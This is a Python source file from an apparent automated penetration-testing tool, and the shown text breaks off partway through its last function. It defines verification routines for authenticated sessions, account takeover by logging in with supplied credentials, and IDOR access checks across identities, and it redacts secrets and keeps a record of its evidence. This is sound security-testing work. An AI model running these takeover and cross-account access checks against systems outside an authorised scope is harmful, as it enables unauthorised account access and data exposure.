            minimal_request=f"POST {url} json={json.dumps(body, ensure_ascii=False)[:600]}",
            scope_asset=url, retests=[f"verify_evm: {method} result matched"],
            extra={"method": method, "result": str(sres)[:300]})
        exchange_refs = list(writeback.get("exchange_refs") or [])
    return json.dumps({"kind": "evm", "verdict": "reproduced" if ok else "unknown",
                       "status": r.get("status"), "result": result,
                       "writeback": writeback, "exchange_refs": exchange_refs,
                       "note": ("验证链上状态/交易结果命中期望；已尝试经 proof gate 升级 "
                                "linked finding" if ok else
                                "未提供 expect_result/expect_contains 或未命中；失败请看 revert/status")},
                      ensure_ascii=False)[:10000]


class VerifySessionArgs(BaseModel):
    credential_id: int = Field(description="要验证的凭据 id（list_credentials 里查）")
    url: str = Field(description="受保护页面/接口 URL（授权范围内）")
    method: str = Field(default="GET", description="HTTP 方法（通常 GET）")
    expect_contains: str = Field(default="", description="认证后响应应包含的标记；用于排除纯匿名页")
    anonymous_url: str = Field(default="", description="匿名基线 URL（默认同 url）")
    finding_id: int = Field(default=0, description="可选：验证通过时回写该 finding（需另一条意图独立复核）")
    allow_relogin: bool = Field(default=True, description="凭据为 candidate/expired 且有登录配方时，先尝试自动重登一次")
    timeout_s: float = Field(default=20.0, description="单请求超时秒")


_SESSION_LOGIN_PAGE_RE = re.compile(
    r"<title>[^<]*(?:登录|Login|Sign\s*in)|用户名或密码错误|用户名或密码不正确|"
    r"账号或密码错误|密码错误|请先登录|您还未登录|请登录|登录后(?:查看|访问)|"
    r"login\s+required|sign\s*in\s+required", re.I)


def _session_quotes(body: str, expect: str = "") -> list[str]:
    """Pick verbatim lines from the authenticated body (first 3000 chars only,
    matching the recorded exchange payload truncation)."""
    region = str(body or "")[:3000]
    lines: list[str] = []
    for raw in region.splitlines():
        s = raw.strip()
        if len(s) >= 6 and len(s) <= 500 and not s.startswith(("<meta", "<link")):
            if s not in lines:
                lines.append(s)
    if expect:
        hit = [s for s in lines if expect in s]
        if hit:
            lines = hit + [s for s in lines if s not in hit]
    if not lines and len(region.strip()) >= 6:
        lines = [region.strip()[:300]]
    return lines[:4]


async def verify_session(ctx: Any, credential_id: int = 0, url: str = "",
                         method: str = "GET", expect_contains: str = "",
                         anonymous_url: str = "", finding_id: int = 0,
                         allow_relogin: bool = True,
                         timeout_s: float = 20.0) -> str:
    """Structured authenticated-session oracle.

    Loads one credential, performs one bounded relogin when its saved recipe is
    available and the session is not verified, then requests the protected URL
    as anonymous and authenticated identities.  Only an authenticated response
    that is not a login/error page, matches ``expect_contains`` (when given) and
    materially differs from the anonymous baseline is promoted through the
    unified proof bridge.  A login-page/identical response marks the credential
    candidate and never upgrades a finding.
    """
    from qsight.core import credential_lifecycle as _credlife
    from qsight.core import credential_state as _cred_state
    from qsight.core import sessions as _sessions

    cid = int(credential_id or 0)
    target = str(url or "").strip()
    base: dict[str, Any] = {"kind": "session", "credential_id": cid,
                            "url": target, "verdict": "unknown", "writeback": None}
    if cid <= 0 or not target:
        return json.dumps({**base, "error": "需要 credential_id 和 url"},
                          ensure_ascii=False)[:4000]
    row = None
    with contextlib.suppress(Exception):
        row = await ctx.store.get_credential(cid)
    if row is None or (row.get("task_id") not in (None, getattr(ctx, "task_id", None))):
        return json.dumps({**base, "error": f"凭据 #{cid} 不存在或不属于本任务"},
                          ensure_ascii=False)[:4000]

    relogin_res: dict[str, Any] | None = None
    meta = _credlife.credential_meta(row)
    status = str(meta.get("session_status") or "").lower()
    if allow_relogin and (status in ("candidate", "expired", "stale")
                          or meta.get("session_valid") is False):
        with contextlib.suppress(Exception):
            relogin_res = await _credlife.relogin(ctx, cid, reason="verify_session")
        with contextlib.suppress(Exception):
            row = await ctx.store.get_credential(cid) or row
            meta = _credlife.credential_meta(row)

    auth_headers = {"User-Agent": "QSight/0.9"}
    with contextlib.suppress(Exception):
        auth_headers.update(await _sessions.auto_headers(
            ctx, target, {}, credential_id=cid))
    anon_url = str(anonymous_url or target).strip() or target
    baseline = await _http_one(ctx, method, anon_url,
                               headers={"User-Agent": "QSight/0.9"},
                               timeout=float(timeout_s or 20), follow_redirects=True,
                               body_limit=8000)
    auth = await _http_one(ctx, method, target, headers=auth_headers,
                           timeout=float(timeout_s or 20), follow_redirects=True,
                           body_limit=8000)
    if not auth.get("ok"):
        return json.dumps({**base, "verdict": "unknown",
                           "error": f"认证请求失败：{auth.get('error') or 'unknown'}",
                           "relogin": relogin_res}, ensure_ascii=False)[:6000]

    abody = str(auth.get("body") or "")
    bbody = str(baseline.get("body") or "")
    astatus = int(auth.get("status") or 0)
    bstatus = int(baseline.get("status") or 0)
    a_login_like = (astatus in (401, 403)
                    or bool(_SESSION_LOGIN_PAGE_RE.search(abody[:6000])))
    b_login_like = (bstatus in (401, 403)
                    or bool(_SESSION_LOGIN_PAGE_RE.search(bbody[:6000])))
    expect = str(expect_contains or "").strip()
    expect_in_auth = (expect in abody) if expect else True
    expect_in_anon = (expect in bbody) if expect else False

    def _fp(res: dict[str, Any]) -> tuple[int, int, str]:
        text = str(res.get("body") or "")
        return (int(res.get("status") or 0), len(text),
                hashlib.sha1(text.encode("utf-8", "replace")).hexdigest()[:16])

    baseline_ok = bool(baseline.get("ok"))
    material_diff = baseline_ok and (_fp(auth) != _fp(baseline))
    authenticated = bool(
        baseline_ok and not a_login_like and expect_in_auth and material_diff
        and not (expect and expect_in_anon))

    base.update({
        "relogin": relogin_res,
        "baseline": {"ok": baseline_ok, "status": bstatus,
                     "len": len(bbody), "login_like": b_login_like},
        "auth": {"status": astatus, "len": len(abody),
                 "login_like": a_login_like, "expect_ok": expect_in_auth},
    })

    if not authenticated:
        reason = ("认证请求返回登录页/登录错误（未建立有效会话）"
                  if a_login_like else
                  "认证响应未包含期望标记" if (expect and not expect_in_auth) else
                  "认证与匿名基线响应无实质差异" if (baseline_ok and not material_diff) else
                  "匿名基线不可用/无法确认会话")
        with contextlib.suppress(Exception):
            await _cred_state.set_status(ctx.store, ctx.task_id, cid, "candidate",
                                         f"verify_session: {reason}")
        with contextlib.suppress(Exception):
            await ctx.store.add_activity(
                ctx.task_id, int(getattr(ctx, "intent_id", 0) or 0), 0,
                "system", "会话验证未通过",
                f"credential #{cid} → candidate：{reason}；"
                f"auth HTTP {astatus} len={len(abody)}；baseline HTTP {bstatus} len={len(bbody)}",
                kind="system")
        audit: dict[str, Any] = {}
        if int(finding_id or 0):
            with contextlib.suppress(Exception):
                frow = await ctx.store._fetchone(
                    "SELECT verify_state FROM findings WHERE task_id=? AND id=?",
                    (ctx.task_id, int(finding_id or 0)))
                if frow is not None and str(frow["verify_state"] or "") == "verified":
                    from qsight.core.contradiction import audit_contradictions
                    audit = await audit_contradictions(ctx.store, ctx.task_id)
        return json.dumps({
            **base, "verdict": "not_authenticated" if baseline_ok else "unknown",
            "reason": reason,
            "contradiction_audit": {"downgraded": [
                x.get("finding_id") for x in (audit.get("downgraded") or [])]},
            "note": "该凭据未建立有效会话；已标 candidate。不能把登录页/同形响应当作认证后证据；"
                    "请重新登录或换只读 oracle。",
        }, ensure_ascii=False)[:8000]

    # Authenticated: mark the credential valid and promote via the common proof bridge.
    with contextlib.suppress(Exception):
        await _cred_state.set_status(ctx.store, ctx.task_id, cid, "verified",
                                     "verify_session: authenticated protected response")
    quotes = _session_quotes(abody, expect)
    safe_req_headers = {k: v for k, v in auth_headers.items()
                        if str(k).lower() not in ("cookie", "authorization", "x-api-key")}
    baseline_payload = _exchange_payload(
        method=method, url=anon_url, status=bstatus,
        req_headers={"User-Agent": "QSight/0.9"},
        resp_headers=baseline.get("headers") or {}, resp_body=bbody)
    auth_payload = _exchange_payload(
        method=method, url=str(auth.get("final_url") or target), status=astatus,
        req_headers=safe_req_headers,
        resp_headers=auth.get("headers") or {}, resp_body=abody)
    detail = (f"verify_session：credential #{cid} 访问 {target} 返回 HTTP {astatus}"
              f"（非登录页，{len(abody)}B）；匿名基线 HTTP {bstatus}"
              f"（{'登录页' if b_login_like else '非登录页'}，{len(bbody)}B）；"
              "两者响应实质不同。")[:400]
    positive = (f"携带 credential #{cid} 请求 {target} → HTTP {astatus}，"
                f"非登录页，长度 {len(abody)}；"
                + (f"包含期望标记 {expect!r}。" if expect else "与匿名响应不同。"))
    negative = (f"匿名请求 {anon_url} → HTTP {bstatus}，长度 {len(bbody)}"
                f"（{'登录页/登录错误' if b_login_like else '非认证页面'}）；"
                "没有携带该凭据。")
    oracle = ("身份差异 oracle：同一受保护入口在匿名与携带已登记凭据时返回不同页面，"
              "认证响应不是登录/错误页且包含认证后内容；只有有效会话才能访问该页面。")
    # Auto-link fallback: if the worker omitted finding_id (common when the
    # finding was reported after the login), link to the unique open takeover
    # finding that references this credential.  Never guess when multiple match.
    _fid = int(finding_id or 0)
    if not _fid:
        with contextlib.suppress(Exception):
            rows = await ctx.store._fetchall(
                "SELECT id,title,COALESCE(evidence,'') evidence,"
                "COALESCE(root_cause,'') root_cause FROM findings"
                " WHERE task_id=? AND COALESCE(status,'')<>'merged'"
                " AND COALESCE(verify_state,'') NOT IN ('discarded','not_reproduced')"
                " ORDER BY id DESC LIMIT 200", (ctx.task_id,)) or []
            cands: list[int] = []
            cred_re = re.compile(
                rf"(?:credential_id\s*[=:]\s*|cred(?:ential)?\s*#\s*|凭据\s*#\s*){cid}(?!\d)",
                re.I)
            for r in rows:
                blob = " ".join(str(r[k] or "") for k in
                                ("title", "evidence", "root_cause"))
                if not re.search(r"接管|管理后台|管理员|admin", blob, re.I):
                    continue
                if cred_re.search(blob):
                    cands.append(int(r["id"]))
            if len(cands) == 1:
                _fid = cands[0]
    _chain_steps = [
        {"step": "anonymous_baseline",
         "request": f"{method.upper()} {anon_url}",
         "status": bstatus, "len": len(bbody),
         "login_like": b_login_like},
        {"step": "authenticated_protected_response",
         "request": f"{method.upper()} {target}",
         "status": astatus, "len": len(abody),
         "login_like": a_login_like, "credential_id": cid,
         "expect_contains": expect},
    ]
    wb = await _bridge_verify_success(
        ctx, _fid, source="verify_session", url=target,
        hint_urls=[target, anon_url], exchange_payloads=[baseline_payload, auth_payload],
        success_detail=detail, positive=positive, negative=negative, oracle=oracle,
        evidence_quotes="\n".join(quotes), proof_level=3,
        note=f"verify_session 独立复现：{detail[:300]}",
        minimal_request=f"{method.upper()} {target} with credential #{cid}",
        scope_asset=target, retests=[f"verify_session: HTTP {astatus}, {len(abody)}B"],
        extra={"credential_id": cid, "baseline_status": bstatus,
               "auth_status": astatus, "expect_contains": expect,
               "chain_steps": _chain_steps})
    # Already-verified finding: do not change its state, but append a second
    # ProofObject carrying the structured chain steps if it has none yet.
    with contextlib.suppress(Exception):
        wb = await _append_chain_proof_for_verified(
            ctx, wb, _fid, chain_steps=_chain_steps, target=target,
            credential_id=cid, positive=positive, negative=negative, oracle=oracle,
            quotes=quotes, source="verify_session", verifier="verify_session:chain",
            retest=f"verify_session: HTTP {astatus}, {len(abody)}B",
            method=method, status=astatus, length=len(abody))
    return json.dumps({
        **base, "verdict": "authenticated", "writeback": wb,
        "exchange_refs": wb.get("exchange_refs") or [],
        "note": "受保护页面在有效凭据下可访问且非登录页；已把凭据标为 verified，"
                "并尝试经 proof gate 升级 linked finding（writeback.gate 为 verified/gap）。",
    }, ensure_ascii=False)[:10000]


class VerifyTakeoverArgs(BaseModel):
    login_url: str = Field(description="登录接口 URL（授权范围内）")
    username: str = Field(description="登录账号")
    password: str = Field(description="登录口令")
    protected_url: str = Field(description="登录后才能访问的受保护页面/接口 URL")
    expect_contains: str = Field(default="", description="认证后响应应包含的标记")
    kind: str = Field(default="form", description="登录请求格式：form 或 json")
    payload_json: str = Field(default="", description="可选自定义登录 JSON（缺的字段按 username_field/password_field 补入，已有值不覆盖）")
    username_field: str = Field(default="username", description="登录表单/JSON 的账号字段名（如 pma_username）")
    password_field: str = Field(default="password", description="登录表单/JSON 的口令字段名（如 pma_password）")
    finding_id: int = Field(default=0, description="可选：验证通过时回写该 finding")
    timeout_s: float = Field(default=20.0, description="单请求超时秒")


async def verify_takeover(ctx: Any, login_url: str = "", username: str = "",
                          password: str = "", protected_url: str = "",
                          expect_contains: str = "", kind: str = "form",
                          payload_json: str = "", username_field: str = "username",
                          password_field: str = "password", finding_id: int = 0,
                          timeout_s: float = 20.0) -> str:
    """Full account-takeover chain: login -> anonymous baseline -> authenticated page.

    Unlike ``verify_session`` (credential already exists), this performs the
    login request itself, records a sanitised login exchange, then promotes a
    3-step chain proof.  It never upgrades a finding on a login-page/identical
    protected response.
    """
    from qsight.core import credential_state as _cred_state
    from qsight.core import credential_lifecycle as _credlife
    from qsight.core import sessions as _sessions
    from qsight.core.capability_tools import _http_full, _tokens_in

    base: dict[str, Any] = {"kind": "takeover", "protected_url": protected_url,
                            "verdict": "unknown", "writeback": None}
    if not login_url or not username or not password or not protected_url:
        return json.dumps({**base, "error": "需要 login_url / username / password / protected_url"},
                          ensure_ascii=False)[:4000]
    kind_l = str(kind or "form").strip().lower()
    if kind_l not in ("form", "json"):
        kind_l = "form"
    uf = str(username_field or "username").strip() or "username"
    pf = str(password_field or "password").strip() or "password"
    payload: dict[str, Any] = {uf: username, pf: password}
    if str(payload_json or "").strip():
        with contextlib.suppress(Exception):
            parsed = json.loads(str(payload_json))
            if isinstance(parsed, dict):
                payload = dict(parsed)
                # payload_json 已有字段优先；只按自定义字段名补缺，避免把
                # 默认 username/password 重复塞进 pma_username/pma_password 之类请求。
                payload.setdefault(uf, username)
                payload.setdefault(pf, password)
    login_headers = {"User-Agent": "QSight/0.9"}
    r = await _http_full(ctx, "POST", login_url, headers=login_headers,
                         form=payload if kind_l == "form" else None,
                         json_body=payload if kind_l == "json" else None,
                         timeout=float(timeout_s or 20))
    status = int(r.get("status") or 0)
    text = str(r.get("text") or "")
    if not r.get("ok") and not status:
        return json.dumps({**base, "verdict": "unknown",
                           "error": f"登录请求失败：{r.get('error') or 'unknown'}"},
                          ensure_ascii=False)[:4000]
    cookies = list(r.get("set_cookies") or [])
    obj = None
    with contextlib.suppress(Exception):
        obj = json.loads(text)
    tokens = _tokens_in(obj)
    res = await _credlife.record_identity_outcome(
        ctx, action="login", url=login_url, method="POST", kind=kind_l,
        username=username, password=password, tokens=tokens, cookies=cookies,
        text=text, status=status, payload=payload, headers=login_headers,
        note="verify_takeover", timeout_s=float(timeout_s or 20))
    cid = int(res.get("credential_id") or 0)
    login_ok = bool(res.get("ok")) and cid > 0
    base.update({"credential_id": cid, "login": {"status": status,
                                                "ok": login_ok,
                                                "cookies": len(cookies),
                                                "location": str(r.get("location") or "")[:120]}})
    if not login_ok:
        return json.dumps({**base, "verdict": "not_authenticated",
                           "reason": "管理员/账号登录未成功（登录页、错误口令或 HTTP 拒绝）",
                           "note": "登录未建立有效会话，不能把后续匿名页面当成接管证明。"},
                          ensure_ascii=False)[:6000]

    # Sanitised login exchange: never persist the raw password/token.
    _secret_keys = {"password", "passwd", "pwd", "token", "access_token", pf.lower()}
    safe_payload = {k: ("<redacted>" if str(k).lower() in _secret_keys
                        else v) for k, v in payload.items()}
    req_body = (json.dumps(safe_payload, ensure_ascii=False) if kind_l == "json" else
                "&".join(f"{k}={v}" for k, v in safe_payload.items()))
    login_payload = _exchange_payload(
        method="POST", url=login_url, status=status, req_body=req_body,
        req_headers=login_headers,
        resp_headers=r.get("headers") or {},
        resp_body=f"[verify_takeover login] HTTP {status}; "
                  f"set-cookie={len(cookies)}; location={r.get('location') or ''}")
    auth_headers = {"User-Agent": "QSight/0.9"}
    with contextlib.suppress(Exception):
        auth_headers.update(await _sessions.auto_headers(
            ctx, protected_url, {}, credential_id=cid))
    with contextlib.suppress(Exception):
        await _cred_state.set_status(ctx.store, ctx.task_id, cid, "candidate",
                                     "verify_takeover: login ok, awaiting protected check")

    baseline = await _http_one(ctx, "GET", protected_url,
                               headers={"User-Agent": "QSight/0.9"},
                               timeout=float(timeout_s or 20), follow_redirects=True,
                               body_limit=8000)
    auth = await _http_one(ctx, "GET", protected_url, headers=auth_headers,
                           timeout=float(timeout_s or 20), follow_redirects=True,
                           body_limit=8000)
    if not auth.get("ok"):
        return json.dumps({**base, "verdict": "unknown",
                           "error": f"受保护页面请求失败：{auth.get('error') or 'unknown'}"},
                          ensure_ascii=False)[:6000]
    abody = str(auth.get("body") or "")
    bbody = str(baseline.get("body") or "")
    astatus = int(auth.get("status") or 0)
    bstatus = int(baseline.get("status") or 0)
    a_login_like = (astatus in (401, 403)
                    or bool(_SESSION_LOGIN_PAGE_RE.search(abody[:6000])))
    b_login_like = (bstatus in (401, 403)
                    or bool(_SESSION_LOGIN_PAGE_RE.search(bbody[:6000])))
    expect = str(expect_contains or "").strip()
    expect_in_auth = (expect in abody) if expect else True
    expect_in_anon = (expect in bbody) if expect else False

    def _fp(res: dict[str, Any]) -> tuple[int, int, str]:
        t = str(res.get("body") or "")
        return (int(res.get("status") or 0), len(t),
                hashlib.sha1(t.encode("utf-8", "replace")).hexdigest()[:16])

    baseline_ok = bool(baseline.get("ok"))
    material_diff = baseline_ok and (_fp(auth) != _fp(baseline))
    authenticated = bool(
        baseline_ok and not a_login_like and expect_in_auth and material_diff
        and not (expect and expect_in_anon))
    base.update({"baseline": {"ok": baseline_ok, "status": bstatus,
                              "len": len(bbody), "login_like": b_login_like},
                 "auth": {"status": astatus, "len": len(abody),
                          "login_like": a_login_like, "expect_ok": expect_in_auth}})
    if not authenticated:
        reason = ("受保护页面在登录后仍返回登录页/错误（会话未建立或未保持）"
                  if a_login_like else
                  "认证响应未包含期望标记" if (expect and not expect_in_auth) else
                  "认证与匿名基线响应无实质差异" if (baseline_ok and not material_diff) else
                  "匿名基线不可用/无法确认会话")
        with contextlib.suppress(Exception):
            await _cred_state.set_status(ctx.store, ctx.task_id, cid, "candidate",
                                         f"verify_takeover: {reason}")
        return json.dumps({**base, "verdict": "not_authenticated", "reason": reason,
                           "note": "登录成功不代表后台可访问；受保护页面未通过，不能升级接管 finding。"},
                          ensure_ascii=False)[:8000]

    with contextlib.suppress(Exception):
        await _cred_state.set_status(ctx.store, ctx.task_id, cid, "verified",
                                     "verify_takeover: login + authenticated protected response")
    quotes = _session_quotes(abody, expect)
    safe_req_headers = {k: v for k, v in auth_headers.items()
                        if str(k).lower() not in ("cookie", "authorization", "x-api-key")}
    baseline_payload = _exchange_payload(
        method="GET", url=protected_url, status=bstatus,
        req_headers={"User-Agent": "QSight/0.9"},
        resp_headers=baseline.get("headers") or {}, resp_body=bbody)
    auth_payload = _exchange_payload(
        method="GET", url=str(auth.get("final_url") or protected_url), status=astatus,
        req_headers=safe_req_headers,
        resp_headers=auth.get("headers") or {}, resp_body=abody)
    detail = (f"verify_takeover：POST {login_url} 登录成功（HTTP {status}，"
              f"credential #{cid}）→ GET {protected_url} HTTP {astatus}（{len(abody)}B，"
              f"非登录页）；匿名基线 HTTP {bstatus}（{len(bbody)}B）。")[:400]
    positive = (f"登录账号 {username} 成功（HTTP {status}，credential #{cid}）；"
                f"随后访问受保护页 {protected_url} → HTTP {astatus}，{len(abody)}B，非登录页"
                + (f"，包含 {expect!r}。" if expect else "，与匿名响应不同。"))
    negative = (f"匿名访问 {protected_url} → HTTP {bstatus}，{len(bbody)}B"
                f"（{'登录页/错误' if b_login_like else '非认证页面'}）；未携带会话。")
    oracle = ("账号接管链 oracle：有效账号口令登录成功 + 同一受保护页匿名登录页/认证非登录页的"
              "实质差异 + 认证响应包含认证后内容；缺任一步都不能证明接管。")
    chain_steps = [
        {"step": "password_login", "request": f"POST {login_url}",
         "status": status, "credential_id": cid, "cookies": len(cookies)},
        {"step": "anonymous_baseline", "request": f"GET {protected_url}",
         "status": bstatus, "len": len(bbody), "login_like": b_login_like},
        {"step": "authenticated_protected_response", "request": f"GET {protected_url}",
         "status": astatus, "len": len(abody), "login_like": a_login_like,
         "credential_id": cid, "expect_contains": expect},
    ]
    wb = await _bridge_verify_success(
        ctx, int(finding_id or 0), source="verify_takeover", url=protected_url,
        hint_urls=[protected_url], exchange_payloads=[login_payload, baseline_payload, auth_payload],
        success_detail=detail, positive=positive, negative=negative, oracle=oracle,
        evidence_quotes="\n".join(quotes), proof_level=3,
        note=f"verify_takeover 独立复现：{detail[:300]}",
        minimal_request=f"POST {login_url} (redacted) → GET {protected_url}",
        scope_asset=protected_url,
        retests=[f"verify_takeover: login HTTP {status}, auth HTTP {astatus}"],
        extra={"credential_id": cid, "chain_steps": chain_steps})
    with contextlib.suppress(Exception):
        wb = await _append_chain_proof_for_verified(
            ctx, wb, int(finding_id or 0), chain_steps=chain_steps,
            target=protected_url, credential_id=cid, positive=positive,
            negative=negative, oracle=oracle, quotes=quotes,
            source="verify_takeover", verifier="verify_takeover:chain",
            retest=f"verify_takeover: login HTTP {status}, auth HTTP {astatus}",
            method="GET", status=astatus, length=len(abody))
    return json.dumps({
        **base, "verdict": "authenticated", "writeback": wb,
        "exchange_refs": wb.get("exchange_refs") or [],
        "note": "登录+匿名基线+认证后台三步均通过；已封存链证明并尝试升级 linked finding。",
    }, ensure_ascii=False)[:10000]


class VerifyIdorArgs(BaseModel):
    url: str = Field(description="包含受害对象（对象 id/路径）的完整 URL")
    method: str = Field(default="GET", description="GET/POST/PUT/PATCH/DELETE")
    headers: dict[str, str] = Field(default_factory=dict, description="附加头（不含认证，认证由 credential_id 注入）")
    body: str = Field(default="", description="可选请求体；越权对象在 body 中时传入")
    victim_credential_id: int = Field(description="对象所属/高权身份 credential id（必须属于本任务）")
    attacker_credential_id: int = Field(default=0, description="攻击者身份 credential id；0=匿名")
    expect_contains: str = Field(min_length=4, description="只在受害对象响应中出现的唯一标记（如他人邮箱/私有字段值）")
    control_url: str = Field(default="", description="负向对照 URL（攻击者访问自己的/无对象资源）；attacker=0 时必填")
    finding_id: int = Field(default=0, description="可选：验证通过时写回该 finding 的 verified 状态")
    timeout_s: float = Field(default=25.0, description="单请求超时秒")


async def verify_idor(ctx: Any, url: str = "", method: str = "GET",
                      headers: dict[str, str] | None = None, body: str = "",
                      victim_credential_id: int = 0, attacker_credential_id: int = 0,
                      expect_contains: str = "", control_url: str = "",
                      finding_id: int = 0, timeout_s: float = 25.0) -> str:
    """IDOR/BOLA 对照 oracle：受害身份可读、攻击身份也可读、匿名/对照不可读。

    这不是“状态码不同就算越权”：要求一个**对象专属标记**（如受害者的邮箱、
    私有字段值）同时出现在受害/攻击身份响应中，并且不出现在匿名（或
    control_url）负向对照里。两个凭据必须属于本任务且不是同一身份；同一账号
    的两个会话不能充当“低权/高权”对照。用于把已发现的越权候选升级为可回查
    evidence + ProofObject 的 finding；只有 confirmed 才写回。
    """
    from qsight.core import sessions as _sessions

    target = str(url or "").strip()
    marker = str(expect_contains or "").strip()
    vcid = int(victim_credential_id or 0)
    acid = int(attacker_credential_id or 0)
    base: dict[str, Any] = {
        "kind": "idor", "url": target, "method": str(method or "GET").upper(),
        "victim_credential_id": vcid, "attacker_credential_id": acid,
        "verdict": "unknown", "writeback": None,
    }
    if not target or vcid <= 0 or len(marker) < 4:
        return json.dumps({**base, "error": "需要 url、victim_credential_id>0 且 expect_contains>=4 字符"}, ensure_ascii=False)[:4000]
    if acid == vcid:
        return json.dumps({**base, "error": "attacker_credential_id 不能等于 victim_credential_id；同一身份不构成越权对照"}, ensure_ascii=False)[:4000]
    ctrl = str(control_url or "").strip()
    if not ctrl and acid == 0:
        return json.dumps({**base, "error": "匿名攻击（attacker=0）必须提供 control_url 作为负向对照"}, ensure_ascii=False)[:4000]
    if not ctrl and base["method"] != "GET":
        return json.dumps({**base, "error": "非 GET 的越权验证必须提供 control_url，避免额外发送匿名写请求"}, ensure_ascii=False)[:4000]

    store = getattr(ctx, "store", None)
    cred_rows: dict[int, dict[str, Any]] = {}
    for cid in {vcid, acid} - {0}:
        row = None
        with contextlib.suppress(Exception):
            row = await store.get_credential(cid) if store is not None else None
        if row is None or (row.get("task_id") not in (None, getattr(ctx, "task_id", None))):
            return json.dumps({**base, "error": f"凭据 #{cid} 不存在或不属于本任务"}, ensure_ascii=False)[:4000]
        cred_rows[cid] = dict(row)
    if acid and vcid in cred_rows and acid in cred_rows:
        u1 = str(cred_rows[vcid].get("username") or "").strip().lower()
        u2 = str(cred_rows[acid].get("username") or "").strip().lower()
        if u1 and u2 and u1 == u2:
            return json.dumps({**base, "error": "两个凭据用户名相同，不能作为不同身份；请换低权/高权账号"}, ensure_ascii=False)[:4000]

    for _k in (headers or {}):
        if str(_k).lower() in ("authorization", "cookie", "x-auth-token", "x-api-key"):
            return json.dumps({**base, "error": "不要在 headers 里传认证头；认证必须通过 "
                                                "victim_credential_id/attacker_credential_id 注入，"
                                                "否则两种身份会共用同一会话"}, ensure_ascii=False)[:4000]
    base_headers = {"User-Agent": "QSight/0.9", **(headers or {})}

    async def _headers_for(cid: int) -> dict[str, str]:
        h = dict(base_headers)
        if cid > 0:
            with contextlib.suppress(Exception):
                h.update(await _sessions.auto_headers(ctx, target, h, credential_id=cid))
        return h

    victim_headers = await _headers_for(vcid)
    attacker_headers = await _headers_for(acid) if acid else dict(base_headers)
    def _identity_header(h: dict[str, str]) -> bool:
        return any(k not in base_headers or base_headers.get(k) != v for k, v in h.items())
    if not _identity_header(victim_headers):
        return json.dumps({**base, "error": f"受害凭据 #{vcid} 未解析出可用会话/认证头；"
                                            "请先登录/刷新凭据，不要用匿名请求冒充受害身份"},
                          ensure_ascii=False)[:4000]
    if acid and not _identity_header(attacker_headers):
        return json.dumps({**base, "error": f"攻击凭据 #{acid} 未解析出可用会话/认证头；"
                                            "请先登录/刷新凭据；若要验证匿名越权请传 attacker_credential_id=0"},
                          ensure_ascii=False)[:4000]
    if acid:
        def _auth_fp(h: dict[str, str]) -> str:
            for k, v in h.items():
                if str(k).lower() in ("authorization", "cookie", "x-auth-token", "x-api-key"):
                    return f"{str(k).lower()}={v}"
            return ""
        fp1, fp2 = _auth_fp(victim_headers), _auth_fp(attacker_headers)
        if fp1 and fp2 and fp1 == fp2:
            return json.dumps({**base, "error": "两个凭据解析出相同的认证头，无法作为不同身份对照；请改用匿名或另一账号"}, ensure_ascii=False)[:4000]

    timeout = float(timeout_s or 25)
    low_label = f"凭据#{acid}" if acid else "匿名"
    victim = await _http_one(ctx, base["method"], target, headers=victim_headers,
                             body=body, timeout=timeout, follow_redirects=True, body_limit=8000)
    attacker = await _http_one(ctx, base["method"], target, headers=attacker_headers,
                               body=body, timeout=timeout, follow_redirects=True, body_limit=8000)
    if ctrl:
        neg = await _http_one(ctx, "GET", ctrl, headers=attacker_headers,
                              timeout=timeout, follow_redirects=True, body_limit=8000)
        neg_target = ctrl
    else:
        # acid>0 且 GET：用匿名访问同一对象作为负向对照（匿名不应看到受害标记）。
        neg = await _http_one(ctx, "GET", target, headers=dict(base_headers),
                              timeout=timeout, follow_redirects=True, body_limit=8000)
        neg_target = target

    def _has_marker(res: dict[str, Any]) -> bool:
        if not res.get("ok"):
            return False
        try:
            status = int(res.get("status") or 0)
        except (TypeError, ValueError):
            status = 0
        return 200 <= status < 400 and marker in str(res.get("body") or "")

    if not victim.get("ok"):
        return json.dumps({**base, "error": f"受害身份请求失败：{victim.get('error') or 'unknown'}",
                           "victim": {"status": victim.get("status"), "error": victim.get("error")},
                           "attacker": {"status": attacker.get("status")}}, ensure_ascii=False)[:6000]
    if not _has_marker(victim):
        return json.dumps({**base, "verdict": "unknown",
                           "error": "受害身份响应不含 expect_contains，无法建立正对照",
                           "victim": {"status": victim.get("status"), "len": victim.get("len")},
                           "attacker": {"status": attacker.get("status"), "len": attacker.get("len")}},
                          ensure_ascii=False)[:6000]
    if not attacker.get("ok") or not _has_marker(attacker):
        return json.dumps({**base, "verdict": "unknown",
                           "error": f"攻击身份（{low_label}）未读到受害标记，不能判定越权",
                           "victim": {"status": victim.get("status"), "len": victim.get("len")},
                           "attacker": {"status": attacker.get("status"), "len": attacker.get("len"),
                                        "error": attacker.get("error")},
                           "control": {"url": neg_target, "status": neg.get("status"),
                                       "contains_marker": marker in str(neg.get("body") or "")}},
                          ensure_ascii=False)[:6000]
    if not neg.get("ok") or marker in str(neg.get("body") or ""):
        return json.dumps({**base, "verdict": "unknown",
                           "error": "负向对照失败或也命中受害标记：标记不唯一/匿名也能访问；"
                                    "请换 control_url 或改用 verify_http 验证未授权访问",
                           "victim": {"status": victim.get("status")},
                           "attacker": {"status": attacker.get("status")},
                           "control": {"url": neg_target, "status": neg.get("status"),
                                       "ok": bool(neg.get("ok")),
                                       "contains_marker": marker in str(neg.get("body") or "")}},
                          ensure_ascii=False)[:6000]

    def _payload(res: dict[str, Any], h: dict[str, str], label: str) -> dict[str, Any]:
        return _exchange_payload(
            method=base["method"], url=target, status=int(res.get("status") or 0),
            req_body=body, resp_body=str(res.get("body") or ""),
            req_headers={"qsight-identity": label},
            resp_headers=res.get("headers") or {},
        )

    attack_payload = _payload(attacker, attacker_headers, low_label)
    victim_payload = _payload(victim, victim_headers, f"victim#{vcid}")
    neg_payload = _exchange_payload(
        method="GET", url=neg_target, status=int(neg.get("status") or 0),
        req_body="", resp_body=str(neg.get("body") or ""),
        req_headers={"qsight-identity": low_label},
        resp_headers=neg.get("headers") or {},
    )
    quotes: list[str] = []
    for line in str(attacker.get("body") or "").splitlines():
        if marker in line:
            quotes.append(line.strip()[:240])
            if len(quotes) >= 3:
                break
    if not quotes:
        quotes = [marker[:240]]
    vst, ast, nst = victim.get("status"), attacker.get("status"), neg.get("status")
    detail = (f"verify_idor：对象 {target} 受害#{vcid} HTTP {vst} 含标记；"
              f"{low_label} HTTP {ast} 也含同一标记；对照 {neg_target} HTTP {nst} 不含标记")
    positive = (f"正对照：受害凭据 #{vcid} 访问对象返回 HTTP {vst} 且含唯一标记 {marker[:120]!r}；"
                f"攻击身份 {low_label} 也返回 HTTP {ast} 且含该标记")
